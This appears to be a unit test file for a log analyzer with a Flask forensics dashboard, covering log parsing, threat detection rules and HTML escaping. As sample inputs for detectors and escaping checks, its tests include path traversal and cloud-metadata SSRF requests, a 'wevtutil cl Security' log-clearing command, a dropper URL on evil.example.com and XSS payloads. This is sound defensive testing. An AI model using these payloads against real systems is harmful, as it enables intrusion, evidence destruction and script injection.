import hashlib
import io
import json
import re
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path
from unittest import mock

from log_analyzer import (
    analyze_lines,
    analyze_log_file,
    analyze_log_files,
    analyze_sources,
    analyze_text,
    create_app,
    parse_log_line,
)
from log_analyzer.forensics import IndicatorStore, extract_indicators
from log_analyzer.format_detection import generate_custom_regex
from log_analyzer.rules import (
    CATEGORY_LABELS,
    CONFIDENCE_LABELS,
    MITRE_TECHNIQUES,
    RULES,
    RULE_BY_ID,
)
from log_analyzer.stats import FieldStatistics, StatisticsEngine, time_bucket


class ParseLogLineTests(unittest.TestCase):
    def test_apache_access_log_extracts_status_and_address(self):
        entry = parse_log_line(
            '192.0.2.4 - - [10/Oct/2026:10:00:00 +0000] "GET /health HTTP/1.1" 200 12',
            1,
        )
        self.assertIsNotNone(entry)
        self.assertEqual(entry.source, "web")
        self.assertEqual(entry.status_code, 200)
        self.assertEqual(entry.ip, "192.0.2.4")
        self.assertEqual(entry.level, "INFO")
        self.assertEqual((entry.http_method, entry.http_path), ("GET", "/health"))

    def test_windows_and_android_levels_are_normalized(self):
        windows = parse_log_line("2016-09-28 04:30:30, Error CBS Failure processing update", 1)
        android = parse_log_line("03-17 16:13:38.811 1702 2395 E WindowManager: operation failed", 2)
        self.assertEqual((windows.source, windows.level), ("windows", "ERROR"))
        self.assertEqual((android.source, android.level), ("android", "ERROR"))

    def test_distributed_system_samples_are_recognized(self):
        examples = [
            ("081109 203615 148 INFO dfs.DataNode: block received", "hdfs"),
            ("2015-10-18 18:01:47,978 INFO [main] org.apache.hadoop: ready", "hadoop"),
            ("17/06/09 20:10:40 INFO executor.Backend: registered", "spark"),
            ("2015-07-29 17:41:44,747 - INFO [peer] - leader elected", "zookeeper"),
            ("[Sun Dec 04 04:47:44 2005] [error] worker failed", "apache"),
            ("- 1117838570 2005.06.03 R02-M1-N0-C:J12-U11 2005-06-03-15.42.50.675872 host RAS KERNEL INFO corrected", "bgl"),
            ("134681 node-246 unix.hw state_change.unavailable 1077804742 1 Component unavailable", "hpc"),
            ("2566692 1897 boot_cmd success 1073991950 1 Command completed", "hpc"),
            ("147394 Interconnect-0N00 switch_module temphigh 1129812510 1 Temperature exceeds threshold", "hpc"),
            ("2286759 full partition status 1061219795 -1 running", "hpc"),
            ("20171223-22:15:29:6|Step_LSC|30002312|onStandStepChanged 3579", "healthapp"),
            ("20171223-22:16:0:119|Step_LSC|30002312|TIME_TICK", "healthapp"),
            ("- 1131566461 2005.11.09 dn228 Nov 9 12:01:01 dn228/dn228 crond(pam_unix)[2915]: session opened", "thunderbird"),
            ("Jan 1 09:29:02 calvisitor-10-105-160-95 sandboxd[129] ([31211]): com.apple deny network-outbound", "mac"),
            ("Jan  5 00:21:07 authorMacBook-Pro Google Chrome[35628]: deprecated API", "mac"),
            ("Jan  3 17:10:11 calvisitor-10-105-160-184 BezelServices 255.10[94]: assertion failed", "mac"),
            ("Jan  3 13:39:50 calvisitor-10-105-160-237 com.apple.xpc.launchd[1] "
             "(com.apple.WebKit.Networking[33438]): service exited", "mac"),
            ("Jan 09 04:09:11 combo syslogd 1.4.1: restart.", "linux"),
            ("Jan 07 08:06:15 combo  -- root[2421]: ROOT LOGIN ON tty2", "linux"),
        ]
        for line, expected_source in examples:
            with self.subTest(source=expected_source):
                self.assertEqual(parse_log_line(line, 1).source, expected_source)

    def test_proxifier_and_thunderbird_formats_are_parsed(self):
        proxifier = parse_log_line(
            "[10.30 16:49:06] chrome.exe *64 - proxy.cse.cuhk.edu.hk:5070 open through proxy HTTPS",
            1,
        )
        thunderbird = parse_log_line(
            "- 1131566461 2005.11.09 dn228 Nov 9 12:01:01 "
            "dn228/dn228 crond(pam_unix)[2915]: session opened for user root by (uid=0)",
            2,
        )
        self.assertEqual((proxifier.source, proxifier.process), ("proxifier", "chrome.exe *64"))
        self.assertTrue(proxifier.parser_recognized)
        self.assertEqual((thunderbird.source, thunderbird.host), ("thunderbird", "dn228"))
        self.assertEqual(thunderbird.timestamp, "2005-11-09 12:01:01")
        self.assertEqual(thunderbird.username, "root")
        self.assertTrue(thunderbird.parser_recognized)

    def test_openstack_web_records_extract_status_and_source_ip(self):
        entry = parse_log_line(
            'nova-api.log.1.2017-05-16_13:53:08 2017-05-16 00:00:00.008 25746 INFO '
            'nova.osapi_compute.wsgi.server [req-id user project - - -] 10.11.10.1 '
            '"GET /v2/servers HTTP/1.1" status: 404 len: 123 time: 0.2',
            1,
        )
        self.assertEqual(entry.source, "openstack")
        self.assertEqual(entry.status_code, 404)
        self.assertEqual(entry.ip, "10.11.10.1")

    def test_syslog_authentication_failure_gets_warning_level(self):
        entry = parse_log_line(
            "Dec 24 06:55:46 LabSZ sshd[24200]: Failed password for root from 198.51.100.7 port 22 ssh2",
            1,
        )
        self.assertEqual(entry.level, "WARNING")
        self.assertEqual(entry.host, "LabSZ")
        self.assertEqual(entry.process, "sshd")
        self.assertEqual(entry.username, "root")

    def test_json_entry_extracts_fields(self):
        entry = parse_log_line(
            '{"timestamp":"2026-10-09T12:00:00Z","level":"warning",'
            '"service":"gateway","message":"denied for 192.0.2.10"}',
            1,
        )
        self.assertEqual(entry.source, "gateway")
        self.assertEqual(entry.level, "WARNING")
        self.assertEqual(entry.ip, "192.0.2.10")
        self.assertEqual(entry.timestamp, "2026-10-09T12:00:00Z")
        self.assertIsNone(entry.host)

    def test_json_entry_normalizes_host_process_user_and_http_fields(self):
        entry = parse_log_line(
            '{"timestamp":"2026-10-09T12:00:00Z","service":"gateway",'
            '"host":"edge-1","process":"nginx","username":"alice",'
            '"method":"post","path":"/login","status_code":401,"message":"denied"}',
            1,
        )
        self.assertEqual(entry.host, "edge-1")
        self.assertEqual(entry.process, "nginx")
        self.assertEqual(entry.username, "alice")
        self.assertEqual(entry.http_method, "POST")
        self.assertEqual(entry.http_path, "/login")
        self.assertEqual(entry.status_code, 401)

    def test_generated_custom_regex_captures_fields_and_message(self):
        sample = (
            "time=2026-10-10T01:02:03Z|host=edge-1|"
            "process=worker[42]:|backend unavailable"
        )
        match = re.fullmatch(generate_custom_regex(sample), sample)
        self.assertIsNotNone(match)
        self.assertEqual(
            match.groupdict(),
            {
                "timestamp": "2026-10-10T01:02:03Z",
                "host": "edge-1",
                "process": "worker[42]",
                "message": "backend unavailable",
            },
        )


class AnalysisTests(unittest.TestCase):
    def test_repeated_ssh_failures_create_correlated_finding(self):
        text = "\n".join(
            f"Dec 24 06:55:{index:02d} host sshd[42]: Failed password for root from 198.51.100.7 port 22 ssh2"
            for index in range(5)
        )
        report = analyze_text(text)
        finding = next(
            item for item in report.findings
            if item["rule_id"] == "repeated-authentication-failures"
        )
        self.assertEqual(finding["severity"], "MEDIUM")
        self.assertEqual(finding["count"], 5)
        self.assertEqual(finding["ip"], "198.51.100.7")
        self.assertEqual(report.risk_level, "MEDIUM")

    def test_success_only_increases_severity_after_repeated_failures(self):
        success = "Dec 24 06:00:00 host sshd[42]: Accepted password for root from 198.51.100.7 port 22 ssh2"
        failures = [
            f"Dec 24 06:01:{index:02d} host sshd[42]: Failed password for root from 198.51.100.7 port 22 ssh2"
            for index in range(5)
        ]
        success_before = analyze_text("\n".join([success, *failures]))
        success_after = analyze_text("\n".join([*failures, success]))
        self.assertEqual(success_before.findings[0]["severity"], "MEDIUM")
        self.assertEqual(success_after.findings[0]["severity"], "HIGH")

    def test_attack_payload_is_reported_with_line_evidence(self):
        report = analyze_text('203.0.113.2 - - [10/Oct/2026:10:00:00 +0000] "GET /../../etc/passwd HTTP/1.1" 404 12')
        event = report.suspicious_events[0]
        self.assertEqual(event["rule_id"], "path-traversal")
        self.assertEqual(event["line_number"], 1)
        self.assertEqual(event["severity"], "HIGH")
        self.assertIn("recommendation", event)

    def test_single_authentication_alert_contributes_to_overall_risk(self):
        report = analyze_text("Failed password for root from 192.0.2.4")
        self.assertEqual(report.suspicious_events[0]["severity"], "MEDIUM")
        self.assertEqual(report.risk_level, "MEDIUM")

    def test_repeated_web_404s_are_correlated(self):
        text = "\n".join(
            f'203.0.113.8 - - [10/Oct/2026:10:00:{index:02d} +0000] "GET /missing{index} HTTP/1.1" 404 12'
            for index in range(10)
        )
        report = analyze_text(text)
        self.assertIn("web-path-scan", [finding["rule_id"] for finding in report.findings])

    def test_benign_input_has_no_security_alerts_and_round_trips(self):
        report = analyze_text("2026-10-09 10:00:00 INFO service started")
        self.assertEqual(report.risk_level, "LOW")
        self.assertEqual(report.suspicious_events, [])
        serialized = json.loads(report.to_json())
        self.assertEqual(serialized["summary"]["total_lines"], 1)
        self.assertIn("sources", serialized)

    def test_report_distinguishes_recognized_generic_blank_and_replacement_lines(self):
        report = analyze_lines([
            "2026-10-09T10:00:00Z INFO app ready\n",
            "unstructured but still scanned\n",
            "\n",
            "2026-10-09T10:00:01Z INFO invalid byte: \ufffd\n",
        ])
        serialized = report.to_dict()
        self.assertEqual(serialized["summary"]["total_lines"], 4)
        self.assertEqual(serialized["summary"]["parsed_entries"], 3)
        self.assertEqual(serialized["summary"]["recognized_entries"], 2)
        self.assertEqual(serialized["summary"]["generic_entries"], 1)
        self.assertEqual(serialized["summary"]["blank_lines"], 1)
        self.assertEqual(serialized["summary"]["decoding_replacement_lines"], 1)

    def test_summary_metrics_are_exact_and_alert_rules_are_counted(self):
        report = analyze_lines([
            "2026-10-09T10:00:00Z INFO service ready\n",
            "unstructured record\n",
            "2026-10-09T10:01:00Z ERROR disk unavailable\n",
            "Failed password for root from 192.0.2.4\n",
        ])
        summary = report.to_dict()["summary"]

        self.assertEqual(summary["parsed_percent"], 50.0)
        self.assertEqual(summary["warning_error_entries"], 2)
        self.assertEqual(summary["timestamped_entries"], 2)
        self.assertEqual(report.alert_rules, {"authentication-failure": 1})

    def test_http_method_distribution_is_reported(self):
        report = analyze_text(
            '192.0.2.4 - - [09/Oct/2026:10:12:13 +0000] "POST /login HTTP/1.1" 401 4'
        )
        self.assertEqual(report.http_methods, {"POST": 1})

    def test_dashboard_entity_rankings_and_http_status_classes(self):
        report = analyze_lines([
            '{"service":"api","host":"edge-1","process":"gateway",'
            '"username":"alice","method":"GET","path":"/","status_code":200,'
            '"message":"ok"}\n',
            '{"service":"api","host":"edge-1","process":"gateway",'
            '"username":"alice","method":"POST","path":"/login","status_code":401,'
            '"message":"denied"}\n',
            "2026-10-09T10:00:00Z ERROR disk unavailable\n",
        ])
        self.assertEqual(report.top_users, [("alice", 2)])
        self.assertEqual(report.top_hosts, [("edge-1", 2)])
        self.assertEqual(report.top_processes, [("gateway", 2)])
        self.assertEqual(report.http_status_classes, {"2xx": 1, "4xx": 1})
        self.assertEqual(report.to_dict()["top_users"], [{"name": "alice", "count": 2}])

    def test_dashboard_entity_tracking_cap_is_reported(self):
        report = analyze_lines(
            f'{{"host":"host-{index}","message":"event"}}\n'
            for index in range(10_001)
        )
        self.assertTrue(report.entity_tracking_truncated)
        self.assertEqual(len(report.top_hosts), 10)

    def test_event_explorer_retains_bounded_normalized_sample(self):
        report = analyze_lines(
            f'{{"timestamp":"2026-10-09T10:{index % 60:02d}:00Z",'
            f'"level":"INFO","host":"edge-{index}",'
            f'"message":"message-{index}"}}\n'
            for index in range(1_005)
        )
        serialized = report.to_dict()

        self.assertEqual(report.parsed_entries, 1_005)
        self.assertEqual(len(serialized["event_rows"]), 1_000)
        self.assertTrue(serialized["event_rows_truncated"])
        self.assertEqual(serialized["event_rows"][0]["line_number"], 1)
        self.assertEqual(serialized["event_rows"][-1]["line_number"], 1_000)
        self.assertEqual(serialized["event_rows"][0]["host"], "edge-0")

    def test_invalid_ipv4_is_not_reported_as_an_address(self):
        report = analyze_text("request from 999.999.1.1")
        self.assertEqual(report.unique_ips, [])

    def test_streaming_analysis_scans_all_lines_and_bounds_alert_evidence(self):
        line = "Failed password for root from 192.0.2.9\n"
        report = analyze_lines(line for _ in range(5_005))

        self.assertEqual(report.total_lines, 5_005)
        self.assertEqual(report.suspicious_event_count, 5_005)
        self.assertEqual(len(report.suspicious_events), 4_000)
        self.assertTrue(report.alerts_truncated)
        self.assertEqual(report.to_dict()["summary"]["suspicious_events"], 5_005)

    def test_local_file_analysis_streams_utf8_with_bom(self):
        with tempfile.TemporaryDirectory() as temp_directory:
            path = Path(temp_directory) / "sample.log"
            path.write_text(
                "\ufeff2026-10-09T10:00:00Z INFO service ready\n"
                "2026-10-09T11:00:00Z ERROR worker failed\n",
                encoding="utf-8",
            )
            report = analyze_log_file(path)

        self.assertEqual(report.total_lines, 2)
        self.assertEqual(report.levels["ERROR"], 1)
        self.assertEqual(report.time_buckets, {"2026-10-09 10:00": 1, "2026-10-09 11:00": 1})

    def test_apache_access_timestamp_is_charted(self):
        report = analyze_text(
            '192.0.2.4 - - [09/Oct/2026:10:12:13 +0000] "GET / HTTP/1.1" 200 4'
        )
        self.assertEqual(report.time_buckets, {"2026-10-09 10:00": 1})

    def test_severity_swimlane_tracks_levels_and_bounds_recent_time_buckets(self):
        start = datetime(2026, 10, 1)
        lines = [
            f"{start + timedelta(hours=hour):%Y-%m-%dT%H:%M:%S}Z "
            f"{'ERROR' if hour % 2 else 'INFO'} event {hour}"
            for hour in range(73)
        ]
        report = analyze_lines(lines)

        self.assertEqual(report.timestamped_entries, 73)
        self.assertEqual(len(report.time_buckets), 72)
        self.assertNotIn("2026-10-01 00:00", report.time_buckets)
        self.assertIn("2026-10-04 00:00", report.time_buckets)
        self.assertTrue(report.time_buckets_truncated)
        self.assertEqual(report.level_timeline["2026-10-04 00:00"], {"INFO": 1})

    def test_cloud_metadata_probe_is_flagged(self):
        report = analyze_text("GET http://169.254.169.254/latest/meta-data/ from 192.0.2.4")
        self.assertEqual(report.suspicious_events[0]["rule_id"], "server-side-request-forgery")
        self.assertEqual(report.risk_level, "HIGH")

    def test_sensitive_file_probe_and_repeated_401s_are_flagged(self):
        access_lines = [
            f'192.0.2.44 - - [09/Oct/2026:10:12:{index:02d} +0000] "GET /login HTTP/1.1" 401 12'
            for index in range(10)
        ]
        access_lines.append(
            '192.0.2.44 - - [09/Oct/2026:10:13:00 +0000] "GET /.env HTTP/1.1" 404 12'
        )
        report = analyze_text("\n".join(access_lines))
        rule_ids = {finding["rule_id"] for finding in report.findings}
        self.assertIn("web-authentication-guessing", rule_ids)
        self.assertIn("sensitive-resource-probe", rule_ids)
        self.assertEqual(report.risk_level, "HIGH")


class FlaskAppTests(unittest.TestCase):
    def setUp(self):
        self.client = create_app({"TESTING": True}).test_client()

    def upload_text(self, text, filename="app.log", **form_data):
        return self.client.post(
            "/analyze",
            data={
                **form_data,
                "log_file": (io.BytesIO(text.encode("utf-8")), filename),
            },
            content_type="multipart/form-data",
        )

    def test_home_page_is_available(self):
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Choose log files", response.data)
        self.assertIn(b"Private by default", response.data)
        self.assertIn(b'type="file"', response.data)
        self.assertIn(b"multiple", response.data)
        self.assertIn(b"Web upload limit", response.data)
        self.assertIn(b"Up to 20 files", response.data)

    def test_upload_renders_analysis_dashboard_in_html(self):
        response = self.client.post(
            "/analyze",
            data={"log_file": (io.BytesIO(b"Failed password for root from 192.0.2.4"), "app.log")},
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"ANALYSIS OVERVIEW", response.data)
        self.assertIn(b"Line-level alerts", response.data)
        self.assertIn(b"Download this report", response.data)
        self.assertIn(b'data-export="json"', response.data)
        self.assertIn(b'data-export="findings"', response.data)
        self.assertIn(b'data-export="statistics"', response.data)
        self.assertIn(b'data-export="records"', response.data)
        self.assertIn(b"Analysis sections", response.data)
        self.assertIn(b"Findings", response.data)
        self.assertIn(b"LINE ALERT RATE", response.data)
        self.assertIn(b"100.0%", response.data)
        self.assertIn(b"app.log", response.data)

    def test_web_analysis_requires_at_least_one_file(self):
        response = self.client.post("/analyze", data={"log_text": "service: permission denied"})
        self.assertEqual(response.status_code, 400)
        self.assertIn(b"Choose at least one log file", response.data)

    def test_empty_submission_returns_to_upload_page(self):
        response = self.client.post("/analyze", data={})
        self.assertEqual(response.status_code, 400)
        self.assertIn(b"Choose at least one log file", response.data)

    def test_web_upload_limit_is_configured_and_documented(self):
        app = create_app({"TESTING": True})
        cap = app.config.get("MAX_CONTENT_LENGTH")
        self.assertIsInstance(cap, int)
        self.assertGreater(cap, 0)
        # The limit is surfaced to the user rather than being implicit.
        page = app.test_client().get("/")
        self.assertIn(b"Web upload limit", page.data)
        self.assertIn(b"command-line tool analyzes local files without a web upload cap", page.data)

    def test_web_upload_over_the_limit_is_rejected_with_guidance(self):
        app = create_app({"TESTING": True, "MAX_CONTENT_LENGTH": 2048})
        response = app.test_client().post(
            "/analyze",
            data={"log_file": (io.BytesIO(b"INFO " + b"x" * 8192), "large.log")},
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 413)
        self.assertIn(b"web upload limit", response.data)
        self.assertIn(b"command-line tool", response.data)

    def test_multiple_files_are_analyzed_together_with_per_file_line_numbers(self):
        response = self.client.post(
            "/analyze",
            data={
                "log_file": [
                    (io.BytesIO(b"2026-10-09T10:00:00Z INFO first file\n"), "alpha.log"),
                    (io.BytesIO(b"2026-10-09T10:05:00Z ERROR second file\n"), "beta.log"),
                ]
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"alpha.log", response.data)
        self.assertIn(b"beta.log", response.data)
        # Two records from two files, both parsed, each with its own digest.
        self.assertIn(b"2 lines", response.data)
        self.assertIn(b"EVIDENCE INTEGRITY", response.data)

    def test_too_many_files_are_rejected(self):
        files = [
            (io.BytesIO(b"INFO line\n"), f"part-{index}.log")
            for index in range(4)
        ]
        app = create_app({"TESTING": True, "MAX_UPLOAD_FILES": 3})
        response = app.test_client().post(
            "/analyze",
            data={"log_file": files},
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn(b"Analyze at most 3 files", response.data)

    def test_dashboard_renders_forensic_sections(self):
        response = self.upload_text(
            "\n".join([
                '203.0.113.7 - - [10/Oct/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 12',
                '203.0.113.7 - - [10/Oct/2026:10:05:00 +0000] "GET /login HTTP/1.1" 401 12',
                '{"timestamp":"2026-10-09T12:00:00Z","host":"edge-1",'
                '"message":"callback to http://evil.example.com/dropper.exe from 203.0.113.7"}',
            ])
        )
        self.assertEqual(response.status_code, 200)
        for needle in (
            b"EVIDENCE INTEGRITY",
            b"INDICATORS OF INTEREST",
            b"Extracted indicators",
            b"Entity timelines",
            b"Timeline quality",
            b"FORENSIC TRIAGE",
            b"203.0.113.7",
            b"evil.example.com",
            b"sha256",
        ):
            with self.subTest(needle=needle):
                self.assertIn(needle, response.data)

    def test_integrity_panel_shows_a_real_digest(self):
        response = self.upload_text("INFO service ready")
        match = re.search(rb'<code class="mono">([0-9a-f]{64})</code>', response.data)
        self.assertIsNotNone(match, "no SHA-256 digest rendered in the integrity panel")
        self.assertEqual(
            match.group(1).decode(), hashlib.sha256(b"INFO service ready").hexdigest()
        )

    def test_anti_forensic_alert_renders_category_confidence_and_mitre(self):
        response = self.upload_text("wevtutil cl Security")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Defense evasion / anti-forensics", response.data)
        self.assertIn(b"High specificity", response.data)
        self.assertIn(b"T1070.001", response.data)
        self.assertIn(b"Clear Windows Event Logs", response.data)
        self.assertIn(b"Why this matched:", response.data)

    def test_findings_render_rationale_and_mitre_justification(self):
        text = "\n".join(
            f"Dec 24 06:55:{index:02d} host sshd[42]: Failed password for root from "
            "198.51.100.7 port 22 ssh2"
            for index in range(5)
        )
        response = self.upload_text(text)
        self.assertIn(b"Repeated authentication failures", response.data)
        self.assertIn(b"T1110", response.data)
        self.assertIn(b"Brute Force", response.data)

    def test_log_type_icons_render_as_svg_markup(self):
        response = self.upload_text(
            "Dec 24 06:55:46 host sshd[42]: Failed password for root from "
            "198.51.100.7 port 22 ssh2"
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"<svg", response.data)
        # If the icon markup were escaped it would render as literal text.
        self.assertNotIn(b"&lt;svg", response.data)

    def test_out_of_order_input_is_reported_as_evidence_quality_not_risk(self):
        response = self.upload_text(
            "\n".join([
                "2026-10-09T10:00:00Z INFO one",
                "2026-10-09T09:00:00Z INFO earlier",
            ])
        )
        self.assertIn(b"Records are not in timestamp order", response.data)
        self.assertIn(b"Evidence quality", response.data)
        self.assertIn(b"LOW PRIORITY", response.data)

    def test_report_renders_source_file_column_for_multiple_files(self):
        response = self.client.post(
            "/analyze",
            data={
                "log_file": [
                    (io.BytesIO(b"INFO a\n"), "alpha.log"),
                    (io.BytesIO(b"INFO b\n"), "beta.log"),
                ]
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"alpha.log", response.data)
        self.assertIn(b"beta.log", response.data)

    def test_uploaded_filename_never_exposes_path_separators(self):
        response = self.client.post(
            "/analyze",
            data={
                "log_file": (
                    io.BytesIO(b"INFO service ready"),
                    "..\\..\\windows\\system32\\config\\evil.log",
                )
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        # Werkzeug strips directory syntax from multipart filenames and the
        # app keeps only the final component, so no path can be shown or used.
        self.assertNotIn(b"..\\", response.data)
        self.assertNotIn(b"system32/config", response.data)

    def test_safe_display_name_keeps_only_the_final_component(self):
        from log_analyzer.web import safe_display_name

        self.assertEqual(
            safe_display_name("..\\..\\windows\\system32\\evil.log"), "evil.log"
        )
        self.assertEqual(safe_display_name("/var/log/app.log"), "app.log")
        self.assertEqual(safe_display_name("C:\\logs\\nginx.log"), "nginx.log")
        self.assertEqual(safe_display_name(""), "log file")
        self.assertEqual(safe_display_name("   "), "log file")
        # Control characters and length are bounded for safe display.
        self.assertEqual(safe_display_name("a\x00b\x1bc.log"), "abc.log")
        self.assertEqual(len(safe_display_name("x" * 500)), 200)

    def test_format_detection_returns_generic_samples_and_pattern(self):
        sample = (
            "time=2026-10-10T01:02:03Z|host=edge-1|"
            "process=worker[42]:|backend unavailable"
        )
        response = self.client.post("/detect-format", json={"sample_text": sample})
        self.assertEqual(response.status_code, 200)
        result = response.get_json()
        self.assertEqual(result["generic"], 1)
        self.assertTrue(result["uncertain"])
        self.assertEqual(result["generic_samples"][0]["pattern"], generate_custom_regex(sample))

    def test_format_detection_rejects_samples_over_256_kib(self):
        response = self.client.post("/detect-format", json={"sample_text": "x" * (256 * 1024 + 1)})
        self.assertEqual(response.status_code, 413)

    def test_uploaded_filename_is_html_escaped(self):
        response = self.client.post(
            "/analyze",
            data={"log_file": (io.BytesIO(b"INFO service ready"), "x<svg onload=alert(1)>.log")},
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        self.assertNotIn(b"<svg onload=alert(1)>", response.data)
        self.assertIn(b"&lt;svg", response.data)

    def test_confirmed_custom_parser_is_applied_during_streaming(self):
        sample = (
            "time=2026-10-10T01:02:03Z|host=edge-1|"
            "process=worker[42]:|backend unavailable"
        )
        pattern = generate_custom_regex(sample)
        content = "\n".join(
            (
                sample,
                "time=2026-10-10T01:03:03Z|host=edge-1|"
                "process=worker[42]:|service ready",
            )
        )
        response = self.upload_text(
            content,
            "custom.log",
            log_format="custom",
            custom_pattern=pattern,
            custom_sample=sample,
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"custom", response.data)
        self.assertIn(b"edge-1", response.data)
        self.assertIn(b"backend unavailable", response.data)

    def test_custom_parser_rejects_unconfirmed_patterns(self):
        response = self.upload_text(
            "unknown|message",
            "custom.log",
            log_format="custom",
            custom_pattern="(?P<message>.*)",
            custom_sample="unknown|message",
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn(b"no longer matches the selected sample", response.data)

    def test_dashboard_contains_charts_and_filterable_line_alerts(self):
        response = self.upload_text("Failed password for root from 198.51.100.7")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Activity charts", response.data)
        self.assertIn(b"Line-level alerts", response.data)
        self.assertIn(b"alert-filter", response.data)
        self.assertIn(b"severity-filter", response.data)
        self.assertIn(b"data-export=", response.data)

    def test_line_alert_records_its_source_file(self):
        report = analyze_sources([
            ("alpha.log", ["Failed password for root from 192.0.2.4\n"]),
        ])
        self.assertEqual(report.suspicious_events[0]["file"], "alpha.log")
        self.assertEqual(report.to_dict()["suspicious_events"][0]["file"], "alpha.log")

    def test_dashboard_renders_field_statistics_and_cross_reference(self):
        response = self.upload_text(
            '192.0.2.4 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4'
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Field statistics", response.data)
        self.assertIn(b"UNIVERSAL FIELD REPORTS", response.data)
        self.assertIn(b"Cross-reference reports", response.data)
        self.assertIn(b"Source address", response.data)
        self.assertIn(b"192.0.2.4", response.data)
        # The matrix pairs a source address with a severity level.
        self.assertIn(b"Source address \xc3\x97 Severity level", response.data)

    def test_field_statistics_values_are_html_escaped(self):
        response = self.upload_text(
            '{"host":"<img src=x onerror=alert(1)>","message":"probe"}'
        )
        self.assertEqual(response.status_code, 200)
        self.assertNotIn(b"<img src=x onerror=alert(1)>", response.data)
        self.assertIn(b"&lt;img", response.data)

    def test_report_json_export_payload_escapes_script_terminators(self):
        response = self.upload_text('service <\\/script><script>alert(1)</script> started')
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"const reportData =", response.data)
        # Flask's tojson escapes the tag delimiters inside the JSON payload.
        self.assertNotIn(b"<script>alert(1)</script>", response.data)

    def test_alert_search_index_includes_user_host_and_request_context(self):
        response = self.upload_text(
            '{"host":"edge-node","username":"alice",'
            '"message":"Failed password for root from 192.0.2.4"}'
        )

        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Rule, source, IP, user, host, or request", response.data)
        self.assertIn(b"data-search=", response.data)
        self.assertIn(b"alice edge-node", response.data)

    def test_dashboard_renders_drill_down_log_record_table(self):
        response = self.upload_text(
            '{"timestamp":"2026-10-09T10:00:00Z","level":"ERROR",'
            '"service":"api","host":"edge-1","username":"alice",'
            '"method":"GET","path":"/health","status_code":503,'
            '"message":"backend unavailable"}'
        )

        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Log records", response.data)
        self.assertIn(b"Filter or sort records", response.data)
        self.assertIn(b"Search fields", response.data)
        self.assertIn(b"IP address", response.data)
        self.assertIn(b"HTTP status", response.data)
        self.assertIn(b"Advanced filters", response.data)
        self.assertIn(b"Match all conditions (AND)", response.data)
        self.assertIn(b"Match any condition (OR)", response.data)
        self.assertIn(b"matches wildcard", response.data)
        self.assertIn(b"const logRecords", response.data)
        self.assertIn(b"activeRecordRulesMatch", response.data)
        self.assertIn(b"click a blue field value", response.data)
        # Multi-file input is filterable and sortable by source file.
        self.assertIn(b'data-sort="file"', response.data)
        self.assertIn(b'["file", "Source file"]', response.data)

    def test_dashboard_shows_plain_language_analysis_summary_and_light_theme(self):
        response = self.upload_text("2026-10-09T10:00:00Z ERROR service unavailable")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Analysis summary", response.data)
        self.assertIn(b"records with usable timestamps", response.data)
        stylesheet = self.client.get("/static/style.css")
        try:
            self.assertEqual(stylesheet.status_code, 200)
            self.assertIn(b"color-scheme: light", stylesheet.data)
            self.assertIn(b"#f5f7fa", stylesheet.data)
            self.assertNotIn(b"color-scheme: dark", stylesheet.data)
        finally:
            stylesheet.close()

    def test_dashboard_renders_parsing_breakdown_and_severity_swimlane(self):
        logs = "\n".join([
            "2026-10-09T10:00:00Z INFO service started",
            "2026-10-09T10:15:00Z ERROR request failed",
            "unstructured vendor message",
            "",
        ])
        response = self.upload_text(logs)

        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Input parsing breakdown", response.data)
        self.assertIn(b"Log activity by severity", response.data)
        self.assertIn(b"swimlane-error", response.data)
        self.assertIn(b"Segments represent shares of all scanned lines", response.data)

    def test_dashboard_renders_entity_charts_and_http_status_classes(self):
        logs = "\n".join(
            [
                '{"service":"api","host":"edge-1","process":"gateway",'
                '"username":"alice","method":"GET","path":"/","status_code":200,'
                '"message":"ok"}',
                '{"service":"api","host":"edge-1","process":"gateway",'
                '"username":"alice","method":"POST","path":"/login","status_code":401,'
                '"message":"denied"}',
                "Failed password for root from 192.0.2.4",
                "2026-10-09T10:00:00Z ERROR disk unavailable",
            ]
        )
        response = self.upload_text(logs)
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Most common users", response.data)
        self.assertIn(b"Most common hosts", response.data)
        self.assertIn(b"Most common processes", response.data)
        self.assertIn(b"HTTP status classes", response.data)
        self.assertIn(b"HTTP response mix", response.data)
        self.assertIn(b"Alert severity mix", response.data)
        self.assertIn(b"Most frequent errors", response.data)
        self.assertIn(b"alice", response.data)
        self.assertIn(b"4xx", response.data)

    def test_report_renders_normalized_request_context(self):
        response = self.upload_text(
            '192.0.2.4 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4'
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"GET /.env", response.data)

    def test_original_log_evidence_is_html_escaped(self):
        response = self.upload_text('GET /<script>alert(1)</script> HTTP/1.1 200')
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"View original log line", response.data)
        self.assertIn(b"&lt;script&gt;", response.data)
        self.assertNotIn(b"<script>alert(1)</script>", response.data)

    def test_benign_report_explains_no_configured_alerts(self):
        response = self.upload_text("service started")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"No configured line-level indicators matched", response.data)

    def test_dedicated_upload_route(self):
        response = self.client.get("/upload")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"Upload your logs", response.data)
